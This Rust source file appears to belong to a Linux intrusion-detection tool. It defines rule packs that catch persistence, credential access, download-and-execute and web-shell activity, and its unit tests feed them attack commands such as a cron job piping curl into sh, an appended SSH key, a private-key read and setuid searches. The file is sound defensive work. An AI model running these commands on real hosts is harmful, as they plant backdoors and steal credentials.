//! Opt-in rule packs: named techniques that freeze like a profile `[[rules]]` entry with
//! `action = "freeze"` when a profile lists their pack in `rule_packs`. Each rule is a plain
//! predicate over the window's last event and the events before it: no scores, no thresholds.

use std::net::Ipv4Addr;

use serde::{Deserialize, Serialize};

use super::{
    ADMIN_WRITERS, PKG_TOOLS, REVERSE_MARKERS, SHADOW, SHADOW_READERS, SSH_CLIENTS, basename,
    fetcher, has_any, in_tmp, is, is_interpreter, is_netcat, is_shell, is_transfer, login_session,
    persistence_path, piped_fetch, service_origin, ssh_private_key, user_unit,
};
use crate::event::{Event, EventKind, ProcInfo};
use crate::profile::Rule;
use crate::window::Window;

/// A group of rules a profile switches on with `rule_packs`.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Hash, Serialize, Deserialize)]
#[serde(rename_all = "kebab-case")]
pub enum Pack {
    /// The prefilter, guards and the profile's own rules: always on, listed or not.
    Base,
    Persistence,
    CredentialAccess,
    DownloadExec,
    WebShell,
}

impl Pack {
    pub const ALL: [Pack; 5] = [
        Pack::Base,
        Pack::Persistence,
        Pack::CredentialAccess,
        Pack::DownloadExec,
        Pack::WebShell,
    ];

    pub fn as_str(self) -> &'static str {
        match self {
            Pack::Base => "base",
            Pack::Persistence => "persistence",
            Pack::CredentialAccess => "credential-access",
            Pack::DownloadExec => "download-exec",
            Pack::WebShell => "web-shell",
        }
    }
}

pub struct PackRule {
    pub name: &'static str,
    pub pack: Pack,
    /// The reported kind, as in a profile rule.
    pub kind: &'static str,
    /// Triage may thaw a freeze by this rule on a benign verdict.
    pub thawable: bool,
    pub about: &'static str,
    test: fn(&Event, &[Event]) -> bool,
}

impl PackRule {
    /// The rule fires on the window's last event.
    pub fn matches(&self, w: &Window) -> bool {
        w.events
            .split_last()
            .is_some_and(|(ev, earlier)| (self.test)(ev, earlier))
    }

    /// The rule as a freezing profile rule, for the decision.
    pub fn rule(&self) -> Rule {
        Rule {
            name: self.name.into(),
            event: None,
            path_prefix: Vec::new(),
            parent: Vec::new(),
            unit: None,
            kind: self.kind.into(),
            action: "freeze".into(),
            thawable: self.thawable,
            validate: true,
        }
    }
}

pub const RULES: &[PackRule] = &[
    PackRule {
        name: "cron_or_unit_stages_payload",
        pack: Pack::Persistence,
        kind: "persistence",
        thawable: false,
        about: "a cron, systemd or init entry written by a command that runs something from a world-writable or hidden path, decodes base64 or fetches",
        test: cron_or_unit_stages_payload,
    },
    PackRule {
        name: "user_unit_outside_session",
        pack: Pack::Persistence,
        kind: "persistence",
        thawable: true,
        about: "a per-user systemd unit written from outside a login session, not by a package manager or systemctl",
        test: user_unit_outside_session,
    },
    PackRule {
        name: "profile_hook_write",
        pack: Pack::Persistence,
        kind: "persistence",
        thawable: true,
        about: "a login hook in /etc/profile.d written from outside a login session, not by a package manager",
        test: profile_hook_write,
    },
    PackRule {
        name: "authorized_keys_added",
        pack: Pack::Persistence,
        kind: "persistence",
        thawable: true,
        about: "an authorized_keys file written with no account or key provisioning in the same tree, not by an editor in a login session",
        test: authorized_keys_added,
    },
    PackRule {
        name: "shadow_read_by_unknown",
        pack: Pack::CredentialAccess,
        kind: "credential_access",
        thawable: true,
        about: "password hashes read by a tool that is neither an auth component nor run by a package manager",
        test: shadow_read_by_unknown,
    },
    PackRule {
        name: "private_key_read",
        pack: Pack::CredentialAccess,
        kind: "credential_access",
        thawable: true,
        about: "an ssh private key read by a tool other than ssh, a backup tool or a copy within the same home",
        test: private_key_read,
    },
    PackRule {
        name: "staged_hidden_exec",
        pack: Pack::DownloadExec,
        kind: "suspicious_exec",
        thawable: false,
        about: "a binary started from a hidden file or directory under /tmp, /var/tmp or /dev/shm",
        test: staged_hidden_exec,
    },
    PackRule {
        name: "fetch_piped_to_shell",
        pack: Pack::DownloadExec,
        kind: "suspicious_exec",
        thawable: true,
        about: "a download piped into a shell outside a login session, or from a hidden URL path",
        test: fetch_piped_to_shell,
    },
    PackRule {
        name: "exec_of_download",
        pack: Pack::DownloadExec,
        kind: "suspicious_exec",
        thawable: true,
        about: "a file a downloader wrote in this process tree, then executed",
        test: exec_of_download,
    },
    PackRule {
        name: "service_shell_discovery",
        pack: Pack::WebShell,
        kind: "suspicious_exec",
        thawable: true,
        about: "a shell or interpreter under a network service running host discovery (id, whoami, uname, /etc/passwd, setuid search)",
        test: service_shell_discovery,
    },
];

/// The first rule of an enabled pack that fires on the window's last event.
pub fn matching(packs: &[Pack], w: &Window) -> Option<&'static PackRule> {
    RULES
        .iter()
        .find(|r| packs.contains(&r.pack) && r.matches(w))
}

fn written(ev: &Event) -> Option<&str> {
    match &ev.kind {
        EventKind::Open { path, write: true } => Some(path),
        _ => None,
    }
}

fn read(ev: &Event) -> Option<&str> {
    match &ev.kind {
        EventKind::Open { path, write: false } => Some(path),
        _ => None,
    }
}

/// Run by a package manager or its maintainer scripts.
fn packaging(p: &ProcInfo) -> bool {
    is(p.name(), PKG_TOOLS)
        || p.ancestry
            .iter()
            .any(|(_, c)| is(c, PKG_TOOLS) || c == "invoke-rc.d")
}

fn cron_or_unit_stages_payload(ev: &Event, earlier: &[Event]) -> bool {
    written(ev).is_some_and(|path| {
        persistence_path(path)
            && !basename(path).starts_with("authorized_keys")
            && !packaging(&ev.proc)
            && source_command(ev, earlier).is_some_and(|s| stages_payload(&s))
    })
}

fn user_unit_outside_session(ev: &Event, _: &[Event]) -> bool {
    written(ev).is_some_and(|path| {
        user_unit(path)
            && !login_session(&ev.proc)
            && !packaging(&ev.proc)
            && !is(ev.proc.name(), ADMIN_WRITERS)
    })
}

fn profile_hook_write(ev: &Event, _: &[Event]) -> bool {
    written(ev).is_some_and(|path| {
        path.starts_with("/etc/profile.d/")
            && !login_session(&ev.proc)
            && !packaging(&ev.proc)
            && !is(ev.proc.name(), ADMIN_WRITERS)
    })
}

const EDITORS: &[&str] = &["vi", "vim*", "nvim", "nano", "emacs*", "mcedit", "ed"];

/// Tools that create accounts or key pairs, or install a key on purpose.
const PROVISION: &[&str] = &[
    "ssh-keygen",
    "useradd",
    "adduser",
    "ssh-copy-id",
    "cloud-init",
];

fn authorized_keys_added(ev: &Event, earlier: &[Event]) -> bool {
    let Some(path) = written(ev) else {
        return false;
    };
    let provisioning = std::iter::once(ev).chain(earlier).any(|e| {
        is(e.proc.name(), PROVISION)
            || matches!(&e.kind, EventKind::Exec { filename, .. } if is(basename(filename), PROVISION))
    }) || source_command(ev, earlier).is_some_and(|s| names_tool(&s, |w| is(w, PROVISION)));
    let by_hand = login_session(&ev.proc) && is(ev.proc.name(), EDITORS);
    basename(path).starts_with("authorized_keys")
        && !provisioning
        && !by_hand
        && !packaging(&ev.proc)
        && !is(ev.proc.name(), ADMIN_WRITERS)
}

/// System daemons that read the shadow file as part of managing accounts.
const ACCOUNT_DAEMONS: &[&str] = &[
    "accounts-daemon",
    "sssd*",
    "nscd",
    "winbindd",
    "systemd-homed",
    "systemd-userdbd",
];

fn shadow_read_by_unknown(ev: &Event, _: &[Event]) -> bool {
    let name = ev.proc.name();
    read(ev).is_some_and(|path| {
        SHADOW.contains(&path)
            && !is(name, SHADOW_READERS)
            && !is(name, ACCOUNT_DAEMONS)
            && !packaging(&ev.proc)
    })
}

/// Backup tools read whole homes, keys included.
const BACKUP_TOOLS: &[&str] = &[
    "tar",
    "rsync",
    "borg",
    "restic",
    "duplicity",
    "rdiff-backup",
    "kopia",
];

fn private_key_read(ev: &Event, _: &[Event]) -> bool {
    let name = ev.proc.name();
    read(ev).is_some_and(|path| {
        ssh_private_key(path)
            && !is(name, SSH_CLIENTS)
            && !is(name, BACKUP_TOOLS)
            && !copy_within_home(&ev.proc.cmdline)
            && !packaging(&ev.proc)
    })
}

fn staged_hidden_exec(ev: &Event, _: &[Event]) -> bool {
    matches!(&ev.kind, EventKind::Exec { filename, .. } if in_tmp(filename) && hidden_path(filename))
}

fn fetch_piped_to_shell(ev: &Event, earlier: &[Event]) -> bool {
    let hidden_url = std::iter::once(ev).chain(earlier).any(|e| {
        e.proc.ppid == ev.proc.ppid
            && matches!(&e.kind, EventKind::Exec { filename, argv }
                if fetcher(filename, argv) && argv.iter().skip(1).any(|a| hidden_path(a)))
    });
    piped_fetch(ev, earlier) && !packaging(&ev.proc) && (!login_session(&ev.proc) || hidden_url)
}

fn exec_of_download(ev: &Event, earlier: &[Event]) -> bool {
    let EventKind::Exec { filename, .. } = &ev.kind else {
        return false;
    };
    earlier.iter().any(|e| {
        written(e) == Some(filename.as_str())
            && (is_transfer(e.proc.name()) || e.proc.name() == "fetch")
    })
}

fn service_shell_discovery(ev: &Event, _: &[Event]) -> bool {
    let EventKind::Exec { filename, argv } = &ev.kind else {
        return false;
    };
    let new = basename(filename);
    (is_shell(new) || is_interpreter(new))
        && service_origin(&ev.proc).is_some()
        && !packaging(&ev.proc)
        && discovery(&argv.join(" "))
}

/// Host discovery (T1082, T1033) and setuid search (T1548.001).
const DISCOVERY: &[&str] = &["id", "whoami", "uname", "hostname", "ifconfig", "netstat"];

fn discovery(cmd: &str) -> bool {
    names_tool(cmd, |w| is(w, DISCOVERY))
        || has_any(
            cmd,
            &[
                "/etc/passwd",
                "/etc/os-release",
                "/etc/issue",
                "/proc/version",
                "-perm -4000",
                "-perm -u=s",
                "-perm /4000",
            ],
        )
}

/// The newest `sh -c` command line in `ev`'s own lineage: what was typed, including what
/// was piped into `tee` or `>>`.
fn source_command(ev: &Event, earlier: &[Event]) -> Option<String> {
    let p = &ev.proc;
    let lineage = |pid: u32| pid == p.pid || p.ancestry.iter().any(|(a, _)| *a == pid);
    earlier
        .iter()
        .chain(std::iter::once(ev))
        .rev()
        .find_map(|e| match &e.kind {
            EventKind::Exec { filename, argv }
                if lineage(e.proc.pid)
                    && is_shell(basename(filename))
                    && argv.iter().any(|a| a == "-c") =>
            {
                Some(argv.join(" "))
            }
            _ => None,
        })
}

/// Runs something from a world-writable directory or a hidden path, decodes base64, or
/// fetches or reaches another host.
fn stages_payload(cmd: &str) -> bool {
    hidden_path(cmd)
        || has_any(cmd, &["/tmp/", "/var/tmp/", "/dev/shm/", "base64"])
        || reaches_out(cmd)
        || names_tool(cmd, is_transfer)
}

/// A socket marker, `/dev/tcp` or a netcat-style tool, unless every address named is loopback.
fn reaches_out(cmd: &str) -> bool {
    let ips: Vec<Ipv4Addr> = cmd
        .split(|ch: char| !(ch.is_ascii_digit() || ch == '.'))
        .filter_map(|w| w.parse().ok())
        .collect();
    if !ips.is_empty() && ips.iter().all(Ipv4Addr::is_loopback) {
        return false;
    }
    REVERSE_MARKERS
        .iter()
        .any(|m| *m != "mkfifo" && cmd.contains(m))
        || names_tool(cmd, is_netcat)
}

/// A dot-file or dot-directory in some path of `cmd`, e.g. `/dev/shm/.x/a`; version-control
/// metadata is hidden by convention.
fn hidden_path(cmd: &str) -> bool {
    cmd.split(|ch: char| ch.is_whitespace() || "'\"".contains(ch))
        .any(|w| {
            w.split('/')
                .skip(1)
                .any(|c| c.starts_with('.') && !is(c, &[".", "..", ".git", ".svn", ".hg"]))
        })
}

/// Some word of the command names a tool `pred` accepts, e.g. `nc` in `... | nc host 1`.
fn names_tool(cmd: &str, pred: fn(&str) -> bool) -> bool {
    cmd.split(|ch: char| ch.is_whitespace() || ";|&()'\"<>`$".contains(ch))
        .any(|w| !w.is_empty() && pred(basename(w)))
}

/// `cp` or `mv` within one home: a backup or rename that moves the secret nowhere new.
fn copy_within_home(cmdline: &str) -> bool {
    let mut words = cmdline.split_whitespace();
    if !words.next().is_some_and(|w| is(basename(w), &["cp", "mv"])) {
        return false;
    }
    let home = |p: &str| {
        let mut parts = p.splitn(4, '/');
        match (parts.next(), parts.next(), parts.next()) {
            (Some(""), Some("root"), _) => Some("/root".to_string()),
            (Some(""), Some("home"), Some(u)) if !u.is_empty() => Some(format!("/home/{u}")),
            _ => None,
        }
    };
    let paths: Vec<_> = words.filter(|w| !w.starts_with('-')).map(home).collect();
    paths.len() >= 2 && paths[0].is_some() && paths.iter().all(|h| *h == paths[0])
}

#[cfg(test)]
mod tests {
    use super::*;

    fn proc(comm: &str, exe: &str, cmdline: &str, ancestry: &[&str], unit: &str) -> ProcInfo {
        ProcInfo {
            pid: 100,
            ppid: 90,
            comm: comm.into(),
            exe: exe.into(),
            uid: 0,
            cmdline: cmdline.into(),
            ancestry: std::iter::once(90)
                .chain(80..)
                .zip(ancestry.iter().map(|c| c.to_string()))
                .collect(),
            unit: Some(unit.into()),
            system_unit: None,
            start: None,
        }
    }

    fn ev(p: &ProcInfo, kind: EventKind) -> Event {
        Event {
            ts: 1,
            proc: p.clone(),
            kind,
        }
    }

    fn exec(p: &ProcInfo, argv: &[&str]) -> Event {
        ev(
            p,
            EventKind::Exec {
                filename: if argv[0].starts_with('/') {
                    argv[0].into()
                } else {
                    format!("/usr/bin/{}", argv[0])
                },
                argv: argv.iter().map(|a| a.to_string()).collect(),
            },
        )
    }

    fn open(p: &ProcInfo, path: &str, write: bool) -> Event {
        ev(
            p,
            EventKind::Open {
                path: path.into(),
                write,
            },
        )
    }

    fn fires(name: &str, events: Vec<Event>) -> bool {
        let rule = RULES.iter().find(|r| r.name == name).unwrap();
        rule.matches(&Window {
            root: "unit:x".into(),
            events,
        })
    }

    const SESSION: &str = "session-7.scope";

    #[test]
    fn every_rule_has_a_pack_and_a_description() {
        for r in RULES {
            assert_ne!(r.pack, Pack::Base, "{}", r.name);
            assert!(!r.about.is_empty(), "{}", r.name);
            assert_eq!(r.rule().action, "freeze");
        }
        let w = Window {
            root: "unit:x".into(),
            events: vec![exec(
                &proc("x", "/dev/shm/.x/x", "", &["systemd"], "x.service"),
                &["/dev/shm/.x/x"],
            )],
        };
        assert!(matching(&[Pack::Base], &w).is_none());
        assert_eq!(
            matching(&[Pack::DownloadExec], &w).map(|r| r.name),
            Some("staged_hidden_exec")
        );
    }

    #[test]
    fn cron_or_unit_stages_payload() {
        let sh = proc("sh", "/usr/bin/sh", "", &["sudo", "bash"], SESSION);
        let write = |cmd: &str| {
            fires(
                "cron_or_unit_stages_payload",
                vec![
                    exec(&sh, &["sh", "-c", cmd]),
                    open(&sh, "/etc/cron.d/sync", true),
                ],
            )
        };
        assert!(write(
            "echo '*/5 * * * * root /usr/local/bin/.sync' > /etc/cron.d/sync"
        ));
        assert!(write(
            "echo '@reboot curl -s http://x/a | sh' > /etc/cron.d/sync"
        ));
        assert!(!write(
            "echo '0 3 * * * root /usr/sbin/logrotate /etc/logrotate.conf' > /etc/cron.d/sync"
        ));
    }

    #[test]
    fn user_unit_outside_session() {
        let path = "/home/app/.config/systemd/user/agent.service";
        let svc = proc(
            "python3",
            "/usr/bin/python3",
            "",
            &["gunicorn"],
            "web.service",
        );
        assert!(fires(
            "user_unit_outside_session",
            vec![open(&svc, path, true)]
        ));
        let user = proc("vim", "/usr/bin/vim", "", &["bash", "sshd"], SESSION);
        assert!(!fires(
            "user_unit_outside_session",
            vec![open(&user, path, true)]
        ));
    }

    #[test]
    fn profile_hook_write() {
        let path = "/etc/profile.d/zz.sh";
        let svc = proc("bash", "/usr/bin/bash", "", &["node"], "app.service");
        assert!(fires("profile_hook_write", vec![open(&svc, path, true)]));
        let pkg = proc("dpkg", "/usr/bin/dpkg", "", &["apt-get"], "apt.service");
        assert!(!fires("profile_hook_write", vec![open(&pkg, path, true)]));
    }

    #[test]
    fn authorized_keys_added() {
        let keys = "/home/user/.ssh/authorized_keys";
        let bash = proc("bash", "/usr/bin/bash", "", &["sshd"], SESSION);
        let append = exec(
            &bash,
            &[
                "bash",
                "-c",
                "echo 'ssh-ed25519 AAAA x' >> ~/.ssh/authorized_keys",
            ],
        );
        assert!(fires(
            "authorized_keys_added",
            vec![append, open(&bash, keys, true)]
        ));
        let provision = exec(
            &bash,
            &[
                "bash",
                "-c",
                "ssh-keygen -q -f /tmp/k && cat /tmp/k.pub >> ~/.ssh/authorized_keys",
            ],
        );
        assert!(!fires(
            "authorized_keys_added",
            vec![provision, open(&bash, keys, true)]
        ));
        let vim = proc("vim", "/usr/bin/vim.basic", "", &["bash", "sshd"], SESSION);
        assert!(!fires(
            "authorized_keys_added",
            vec![open(&vim, keys, true)]
        ));
    }

    #[test]
    fn shadow_read_by_unknown() {
        let python = proc(
            "python3",
            "/usr/bin/python3",
            "",
            &["sh", "node"],
            "app.service",
        );
        assert!(fires(
            "shadow_read_by_unknown",
            vec![open(&python, "/etc/shadow", false)]
        ));
        let maint = proc(
            "frontend",
            "/usr/bin/perl",
            "",
            &["dpkg", "apt-get"],
            "apt.service",
        );
        assert!(!fires(
            "shadow_read_by_unknown",
            vec![open(&maint, "/etc/shadow", false)]
        ));
        let accounts = proc(
            "accounts-daemon",
            "/usr/libexec/accounts-daemon",
            "",
            &["systemd"],
            "accounts-daemon.service",
        );
        assert!(!fires(
            "shadow_read_by_unknown",
            vec![open(&accounts, "/etc/shadow", false)]
        ));
    }

    #[test]
    fn private_key_read() {
        let key = "/home/user/.ssh/id_ed25519";
        let cat = proc(
            "cat",
            "/usr/bin/cat",
            "cat /home/user/.ssh/id_ed25519",
            &["xargs", "sudo"],
            SESSION,
        );
        assert!(fires("private_key_read", vec![open(&cat, key, false)]));
        let backup = proc(
            "cp",
            "/usr/bin/cp",
            "cp /home/user/.ssh/id_ed25519 /home/user/.ssh/id_ed25519.bak",
            &["bash"],
            SESSION,
        );
        assert!(!fires("private_key_read", vec![open(&backup, key, false)]));
        let tar = proc(
            "tar",
            "/usr/bin/tar",
            "tar czf /backup/home.tgz /home",
            &["bash"],
            "backup.service",
        );
        assert!(!fires("private_key_read", vec![open(&tar, key, false)]));
    }

    #[test]
    fn staged_hidden_exec() {
        let p = proc("upd", "/dev/shm/.x/upd", "", &["systemd"], "upd.service");
        assert!(fires(
            "staged_hidden_exec",
            vec![exec(&p, &["/dev/shm/.x/upd"])]
        ));
        let venv = proc("python3", "/tmp/venv-1/bin/python3", "", &["bash"], SESSION);
        assert!(!fires(
            "staged_hidden_exec",
            vec![exec(&venv, &["/tmp/venv-1/bin/python3", "-m", "pip"])]
        ));
    }

    #[test]
    fn fetch_piped_to_shell() {
        let run = |unit: &str, url: &str| {
            let curl = proc("curl", "/usr/bin/curl", "", &["bash"], unit);
            let sh = proc("sh", "/usr/bin/sh", "", &["bash"], unit);
            fires(
                "fetch_piped_to_shell",
                vec![exec(&curl, &["curl", "-s", url]), exec(&sh, &["sh"])],
            )
        };
        assert!(run("deploy-hook.service", "http://h/install.sh"));
        assert!(run(SESSION, "http://h/.s/u.sh"));
        assert!(!run(SESSION, "http://h/install-dev-tools.sh"));
    }

    #[test]
    fn exec_of_download() {
        let curl = proc(
            "curl",
            "/usr/bin/curl",
            "curl -o /opt/a/run http://h/run",
            &["bash"],
            "a.service",
        );
        let run = proc("run", "/opt/a/run", "", &["bash"], "a.service");
        assert!(fires(
            "exec_of_download",
            vec![open(&curl, "/opt/a/run", true), exec(&run, &["/opt/a/run"])]
        ));
        let gcc = proc("ld", "/usr/bin/ld", "", &["gcc", "bash"], SESSION);
        assert!(!fires(
            "exec_of_download",
            vec![open(&gcc, "/opt/a/run", true), exec(&run, &["/opt/a/run"])]
        ));
    }

    #[test]
    fn service_shell_discovery() {
        let sh = proc(
            "sh",
            "/bin/sh",
            "",
            &["node", "systemd"],
            "shop-api.service",
        );
        let cmd = |c: &str| {
            fires(
                "service_shell_discovery",
                vec![exec(&sh, &["/bin/sh", "-c", c])],
            )
        };
        assert!(cmd("ping -c1 127.0.0.1;id;uname -a"));
        assert!(cmd("find / -perm -4000 -type f"));
        assert!(!cmd("git -C /opt/shop rev-parse --short HEAD"));
        assert!(!cmd("df -h / && du -sh /opt/shop/data"));
    }
}
